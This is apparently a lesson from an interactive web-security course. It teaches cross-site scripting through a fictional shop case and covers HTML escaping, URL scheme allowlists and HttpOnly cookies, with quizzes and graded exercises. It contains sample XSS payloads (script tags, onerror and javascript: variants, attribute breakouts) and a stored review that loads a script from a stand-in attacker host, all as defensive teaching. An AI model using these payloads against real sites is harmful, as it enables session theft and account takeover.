---
title: Cross-Site Scripting and Escaping
---
In Module 4 you saw the shop's search page repeat a script straight back to you. Someone else has noticed too. At 09:07 on Thursday, two minutes after someone logged in to the web server as **emeka**, the same address sent the search page a script of its own. Find the request in the evidence:

```shell sim label="Analyst workstation"
grep "search" evidence/access.log
```

`%3C` and `%3E` are the encoded forms of `<` and `>` (Module 9), so the search term was `<script>alert(1)</script>`. Amara laughs. "`alert(1)` pops up a box with the number 1 in it. What harm can a box do?"

On its own, none. The box is a test. If it appears, the attacker has learned that this page will run any script they put in the address, and a real script can do anything the visitor can do on that page. The attack is called **cross-site scripting**, or **XSS** (the X stands for "cross", because "CSS" already meant style sheets).

This module is about attacks that happen in the visitor's **browser**, the program people use to view websites, rather than on the server. In this lesson you will see how a page ends up running a stranger's script, stop it with escaping, and limit the damage when something slips through.

## How a page ends up running a stranger's script

A web page is text written in **HTML**. Tags in angle brackets tell the browser what each piece is: `<b>` starts bold text and `</b>` ends it, and `<script>` starts a **script**, a small program in the JavaScript language that the browser runs as soon as it reads it.

The shop builds its search page by gluing the visitor's search term into the HTML, the same habit that caused Module 9's SQL injection:

```python run
def search_page(term):
    return f"<p>Results for: <b>{term}</b></p>"

print(search_page("garri"))
print(search_page("<i>garri</i>"))
print(search_page("<script>alert(1)</script>"))
```

The first page is fine. In the second, the browser shows "garri" in italics: a visitor has changed the page's layout, which is already a warning sign. In the third, the browser meets a `<script>` tag and runs it. By the time the page reaches the browser it is one string of text, so the browser cannot tell Chidi's HTML from the visitor's. Data has become code, exactly as in Module 9.

To check what a browser would do with a page, this module uses a small helper. You do not need to follow every line. It reads a page with Python's `html.parser`, which splits HTML into tags the way a browser does, and lists anything a browser would treat as code: `<script>` tags, attributes whose names start with `on` (such as `onerror`, code that runs when something happens) and links that start with `javascript:`.

%% file browser.py
# browser.py: a tiny model of the part of a browser that decides what runs.
from html.parser import HTMLParser

class _Reader(HTMLParser):
    def __init__(self):
        super().__init__()
        self.found = []

    def handle_starttag(self, tag, attrs):
        if tag == "script":
            self.found.append("<script> tag")
        for name, value in attrs:
            if name.startswith("on"):
                self.found.append(f"{name} on <{tag}>")
            address = "".join(ch for ch in value or "" if ch not in "\t\r\n").strip().lower()
            if name in ("href", "src", "action") and address.startswith("javascript:"):
                self.found.append(f"javascript: link on <{tag}>")

def would_run(page):
    """List everything in the page that a browser would treat as code."""
    reader = _Reader()
    reader.feed(page)
    return reader.found
%% end

```python run
from browser import would_run

def search_page(term):
    return f"<p>Results for: <b>{term}</b></p>"

for term in ["garri", "<i>garri</i>", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>"]:
    print(repr(term), "->", would_run(search_page(term)))
```

Look at the last term. It contains no `<script>` tag, so a filter that searches for the word "script" misses it. `<img src=x onerror=...>` asks for an image called `x`, which does not exist, and the browser runs the `onerror` code when loading fails. Attackers know hundreds of spellings like this. The helper catches the common ones, not every trick, which is why the fix must never be "search for bad things".

## What a script on the page can do

A script that runs on TundeMart's page runs *as* TundeMart, with everything the page has:

- It can read the page, including any names, addresses and orders shown on it.
- It can read the visitor's **cookies** (Module 4), including the `session` cookie that keeps them logged in, unless the cookie is marked HttpOnly. A stolen session cookie lets the attacker be that person without knowing the password.
- It can send requests to the shop in the visitor's name: change a price, place an order, create a staff account.
- It can redraw the page, for example with a fake "Your session has expired, log in again" box that sends the password to the attacker.

The attacker's next move would be to put a script in a search link and send it to staff. The link really does lead to TundeMart's own shop, so it looks trustworthy. When a logged-in staff member opens it, the attacker's script runs inside their session. That is the "cross-site" part: the script comes from someone else but runs in your site.

XSS comes in three kinds:

- **Reflected XSS**: the script travels in the link, and the page sends it straight back. The shop's search page has this.
- **Stored XSS**: the website saves the script, for example in a product review, and serves it to everyone who opens the page. Nobody has to click a strange link.
- **DOM-based XSS**: the page's own JavaScript copies text from the address into the page, so the script never passes through the server at all.

Stored XSS can spread by itself. In October 2005, Samy Kamkar put a script in his MySpace profile that added him as a friend of anyone who viewed it and copied itself into their profile. More than a million profiles were infected in under 20 hours, MySpace took the site offline to clean it up, and Kamkar later agreed a plea deal on a felony charge.

%% redteam What alert(1) is really testing
Testers and attackers both use `alert(1)` because it proves the point without doing harm or drawing attention. Once the box appears, the attacker swaps it for a script that loads their real code from another server, and the link they send to staff looks no different to its victim.
%% end

## The fix: escaping

**Escaping** replaces the characters HTML treats as special with harmless codes called **entities**: `<` becomes `&lt;`, `>` becomes `&gt;`, `&` becomes `&amp;`, and quotes become `&quot;` and `&#x27;`. The browser shows an entity as the character it stands for, but never treats it as part of a tag. Python's `html.escape()` does this:

```python run
import html

print(html.escape("<script>alert(1)</script>"))
print(html.escape("Fish & chips"))
print(html.escape('Ada said "hi"'))
print(html.escape("Mama's Kitchen"))
```

The customer still sees exactly what they typed, apostrophe and all, but the browser no longer obeys it. Rebuild the search page with escaping and ask the helper again:

```python run
import html
from browser import would_run

def search_page(term):
    return f"<p>Results for: <b>{html.escape(term)}</b></p>"

for term in ["garri", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>"]:
    page = search_page(term)
    print(page)
    print("   runs:", would_run(page))
```

Nothing runs. Now send the 09:07 request to the live shop and to the staging copy (the hardened server you have compared before):

```shell sim label="Analyst workstation"
curl -s "http://shop.tundemart.internal/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -s "https://staging.tundemart.internal/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
```

The live shop sends the `<script>` tag back as it arrived, so a browser would run it. Staging sends `&lt;script&gt;`, so a browser would show the text on screen. Staging is fixed and the shop is not, and the log shows that an attacker has noticed.

Two rules keep escaping reliable:

1. **Escape when you output, not when you store.** Save exactly what the customer typed (with placeholders, from Module 9) and escape at the moment it goes into a page. The same text may later appear in an email or a spreadsheet, and each place has its own rules.
2. **Escape everything that came from outside**: search terms, names, reviews, addresses, and data from your own database, because someone outside may have put it there.

In real projects a **template engine** does the first rule for you. Jinja2 (used by Flask) and Django's templates escape `{{ name }}` automatically in HTML pages. The bugs return when someone switches it off, with `|safe` in Jinja2 or `mark_safe()` in Django, or builds HTML with f-strings, as the shop does.

%% question q-xss-escape | predict
What does this print?
```python
import html
print(html.escape('<b>"Ada" & Co</b>'))
```
%% answer
&lt;b&gt;&quot;Ada&quot; &amp; Co&lt;/b&gt;
%% explain
Every special character is replaced: `<` and `>` become `&lt;` and `&gt;`, each double quote becomes `&quot;` and the ampersand becomes `&amp;`. Letters and spaces are left alone.
%% end

## Where the text lands matters

Text between two tags is the simplest place. Values inside a tag's **attributes** (the `name="value"` parts) need more care:

```python run
import html
from browser import would_run

name = '" autofocus onfocus="alert(1)'
print(would_run(f'<input value="{html.escape(name, quote=False)}">'))
print(would_run(f'<input value="{html.escape(name)}">'))

sneaky = "x onmouseover=alert(1)"
print(would_run(f"<input value={html.escape(sneaky)}>"))
print(would_run(f'<input value="{html.escape(sneaky)}">'))
```

With `quote=False`, `html.escape()` leaves quotes alone, so the name closes the `value` attribute and adds an `onfocus` attribute of its own. `autofocus` makes the browser jump to the box when the page opens, which fires `onfocus` without a single click. The default, `quote=True`, escapes the quotes too. The third line puts no quotes around the attribute, so a space is enough to start a new one. Always write attribute values in double quotes.

Links are different again:

```python run
import html
from urllib.parse import urlsplit
from browser import would_run

def link(url):
    return f'<a href="{html.escape(url)}">my shop</a>'

for url in ["https://mamaskitchen.example", "javascript:alert(1)", " JavaScript:alert(1)", "java\tscript:alert(1)"]:
    print(repr(url), "->", would_run(link(url)), "| scheme:", urlsplit(url.strip()).scheme)
```

A `javascript:` address contains no special characters, so escaping leaves it unchanged, and the browser runs the code when someone clicks. Browsers also ignore capital letters, spaces at the start and even a tab in the middle of the word. `urlsplit()` from `urllib.parse` splits an address into parts in the same forgiving way, and `.scheme` is the part before the colon. The safe rule is an allowlist (Module 9): accept `http` and `https`, and show anything else as plain text.

| Where the text goes | Example | What to do |
| --- | --- | --- |
| Between tags | `<b>TEXT</b>` | `html.escape()` |
| Inside an attribute | `<input value="TEXT">` | `html.escape()` with quotes escaped, value always in double quotes |
| A link address | `<a href="TEXT">` | allow only `http` and `https`, then `html.escape()` |
| Inside a script | `<script>var x = TEXT</script>` | avoid it: put the data in an escaped attribute and let the script read it |

## Stored XSS: one review, every visitor

Suppose the shop lets customers review products. Femi's "review" contains a script tag that loads code from the attacker's server:

```python run
import html, sqlite3
from browser import would_run

con = sqlite3.connect(":memory:")
con.execute("CREATE TABLE reviews (name TEXT, text TEXT)")
con.executemany("INSERT INTO reviews VALUES (?, ?)", [
    ("Ngozi", "Fresh garri, quick delivery. 5 stars!"),
    ("Femi", 'Great rice<script src="https://evil.example/steal.js"></script>'),
])

def reviews_page(escape):
    items = []
    for name, text in con.execute("SELECT name, text FROM reviews"):
        if escape:
            name, text = html.escape(name), html.escape(text)
        items.append(f"<li><b>{name}</b>: {text}</li>")
    return "<ul>" + "".join(items) + "</ul>"

print("Not escaped:", would_run(reviews_page(escape=False)))
print("Escaped:    ", would_run(reviews_page(escape=True)))
print(reviews_page(escape=True))
```

The review was saved with placeholders, so the database is safe and holds exactly what Femi typed. The danger is only at the moment of display, and escaping there protects every visitor at once.

DOM-based XSS lives in the page's JavaScript, so you fix it in JavaScript. Setting `innerHTML` makes the browser read text as HTML; setting `textContent` makes it plain text:

```javascript
// Unsafe: the browser reads the search term as HTML
results.innerHTML = "Results for: " + params.get("q");
// Safe: the browser shows it as text
results.textContent = "Results for: " + params.get("q");
```

A `<script>` tag added through `innerHTML` does not run, but `<img src=x onerror=...>` does, so `innerHTML` with outside text is never safe.

%% question q-xss-context | choice
A customer's website address goes into `<a href="...">` on their profile. Why is `html.escape()` alone not enough?
%% choice correct
An address such as `javascript:alert(1)` has no special characters, so escaping leaves it unchanged and a click runs it
%% choice
`html.escape()` does not work on text that goes inside attributes
%% choice
Browsers turn entities back into tags when they appear in links
%% choice
Escaped addresses are too long for browsers to open
%% explain
Escaping stops text from forming tags or leaving an attribute, but `javascript:alert(1)` does neither: it is a perfectly ordinary attribute value that happens to be code. Allow only `http` and `https` addresses, then escape them.
%% end

## Limiting the damage: HttpOnly cookies

Escaping is the fix. Cookie settings decide how bad things get if a page is missed. Module 4 showed you that the shop's session cookie has no flags at all; look again:

```shell sim label="Analyst workstation"
curl -sI http://shop.tundemart.internal/ | grep -i "set-cookie"
curl -sI https://staging.tundemart.internal/ | grep -i "set-cookie"
```

The words after the cookie's value are its **flags**. Python's `http.cookies` module can read them for you:

```python run
from http.cookies import SimpleCookie

def cookie_flags(header):
    jar = SimpleCookie()
    jar.load(header)
    for name, morsel in jar.items():
        print(name, "| HttpOnly:", bool(morsel["httponly"]), "| Secure:", bool(morsel["secure"]),
              "| SameSite:", morsel["samesite"] or "not set")

cookie_flags("session=4f2a9c1e7b; Path=/")
cookie_flags("session=7c1f9e04a2b86d35f0e1c7a9b4d25e68; Path=/; HttpOnly; Secure; SameSite=Lax")
```

`SimpleCookie` holds cookies the way a browser's cookie jar does, and each entry (a "morsel") remembers its flags. As a reminder from Module 4: **HttpOnly** stops page scripts reading the cookie, so an injected script cannot steal it; **Secure** keeps the cookie on HTTPS; **SameSite** decides whether other websites can make the browser send it, which is the subject of the next lesson. The live shop sets none of them.

%% blueteam HttpOnly is a seat belt, not the brakes
With HttpOnly, an injected script can no longer copy the session cookie and use it from the attacker's own computer. It can still act inside the victim's open page, sending requests as them. Set the flag on every session cookie, and still escape every output.
%% end

%% question q-xss-httponly | multi
Chidi adds `HttpOnly` to the shop's session cookie but does not fix the search page yet. Which statements are true?
%% choice correct
A script injected through the search page can no longer read the session cookie
%% choice correct
The browser still sends the cookie to the shop with every request
%% choice
The search page can no longer be used for cross-site scripting
%% choice
An injected script can no longer send requests in the visitor's name
%% explain
HttpOnly hides the cookie from scripts, but the browser keeps sending it, which is how the visitor stays logged in. That also means an injected script can still send requests in the visitor's name, so the search page must still be fixed with escaping.
%% end

## Your turn

%% exercise ex-xss-welcome | Escape a greeting
Write `welcome(name)` that returns `<p>Welcome back, NAME!</p>`, with `NAME` escaped by `html.escape()`.
%% starter
import html

def welcome(name):
    # Escape the name before it goes into the page
    pass
%% solution
import html

def welcome(name):
    return f"<p>Welcome back, {html.escape(name)}!</p>"
%% tests
from browser import would_run
expect(welcome("Ngozi"), "<p>Welcome back, Ngozi!</p>", "an ordinary name")
expect(welcome("Mama's Kitchen"), "<p>Welcome back, Mama&#x27;s Kitchen!</p>", "apostrophes are escaped")
expect(welcome("<script>alert(1)</script>"), "<p>Welcome back, &lt;script&gt;alert(1)&lt;/script&gt;!</p>", "a script tag")
check(would_run(welcome("<img src=x onerror=alert(1)>")) == [], "nothing in the greeting would run")
check(calls("escape"), "use html.escape()")
%% hint
`html.escape(name)` returns the name with `<`, `>`, `&` and quotes replaced by entities.
%% hint
Put the escaped name inside an f-string: `f"<p>Welcome back, {html.escape(name)}!</p>"`.
%% end

%% exercise ex-xss-reviews | A safe review list
Write `review_list(reviews)`. It takes a list of `(name, text)` pairs and returns one string: `<ul>`, then `<li><b>NAME</b>: TEXT</li>` for each review, then `</ul>`, with both `NAME` and `TEXT` escaped. An empty list gives `<ul></ul>`.
%% starter
import html

def review_list(reviews):
    items = []
    for name, text in reviews:
        # Escape both parts, then add one <li> to items
        pass
    return "<ul>" + "".join(items) + "</ul>"
%% solution
import html

def review_list(reviews):
    items = []
    for name, text in reviews:
        items.append(f"<li><b>{html.escape(name)}</b>: {html.escape(text)}</li>")
    return "<ul>" + "".join(items) + "</ul>"
%% tests
from browser import would_run
expect(review_list([]), "<ul></ul>", "no reviews")
expect(review_list([("Ngozi", "Fresh & quick")]), "<ul><li><b>Ngozi</b>: Fresh &amp; quick</li></ul>", "one review")
bad = [("Femi", '<script src="https://evil.example/s.js"></script>'), ('<img src=x onerror=alert(1)>', "Nice")]
check(would_run(review_list(bad)) == [], "neither the name nor the text can run code")
expect(review_list(bad).count("<li>"), 2, "one <li> per review")
%% hint
Inside the loop, build `f"<li><b>{html.escape(name)}</b>: {html.escape(text)}</li>"` and add it with `items.append(...)`.
%% hint
Escape the name as well as the text: an attacker can type anything into either box.
%% end

%% exercise ex-xss-link | Challenge: links only to web addresses
Write `shop_link(url, label)` for customer profiles. If the address's scheme (use `urlsplit(url.strip()).scheme`) is `http` or `https`, return `<a href="URL">LABEL</a>` with both parts escaped, using the stripped address. Otherwise return only the escaped label, with no link.
%% starter
import html
from urllib.parse import urlsplit

def shop_link(url, label):
    # Allow only http and https addresses
    pass
%% solution
import html
from urllib.parse import urlsplit

def shop_link(url, label):
    url = url.strip()
    if urlsplit(url).scheme in ("http", "https"):
        return f'<a href="{html.escape(url)}">{html.escape(label)}</a>'
    return html.escape(label)
%% tests
from browser import would_run
expect(shop_link("https://mamaskitchen.example", "Mama's Kitchen"), '<a href="https://mamaskitchen.example">Mama&#x27;s Kitchen</a>', "a normal shop link")
expect(shop_link(" HTTP://ofada.example ", "Ofada"), '<a href="HTTP://ofada.example">Ofada</a>', "capitals and spaces around the address")
expect(shop_link("javascript:alert(1)", "Click me"), "Click me", "a javascript: address")
expect(shop_link("JaVaScRiPt:alert(1)", "<b>Hi</b>"), "&lt;b&gt;Hi&lt;/b&gt;", "mixed capitals, and the label is escaped")
expect(shop_link("java\tscript:alert(1)", "Tab"), "Tab", "a tab inside the word")
check(would_run(shop_link('https://x.example/" onmouseover="alert(1)', "x")) == [], "quotes in the address cannot add an attribute")
%% hint
`urlsplit(url).scheme` gives the part before the colon in lower case, and it ignores tabs and line breaks the way browsers do.
%% hint
Strip the address first, check `in ("http", "https")`, and escape both the address and the label in the link.
%% end

## What you learned

- **Cross-site scripting (XSS)** happens when a page includes outside text as HTML, so the browser runs a stranger's script as if it were the site's own.
- A script on your page can read what the page shows, read cookies that lack HttpOnly, send requests in the visitor's name and fake login boxes.
- **Reflected** XSS travels in a link, **stored** XSS is saved by the site and hits every visitor, and **DOM-based** XSS happens in the page's own JavaScript.
- **Escaping** with `html.escape()` turns special characters into entities. Escape every piece of outside text at the moment of output; template engines do it for you unless someone switches it off.
- The context matters: keep attribute values in double quotes, allow only `http` and `https` in links, and use `textContent` rather than `innerHTML` in JavaScript.
- **HttpOnly** stops scripts reading a cookie and **Secure** keeps it on HTTPS. They limit the damage; they do not replace escaping.
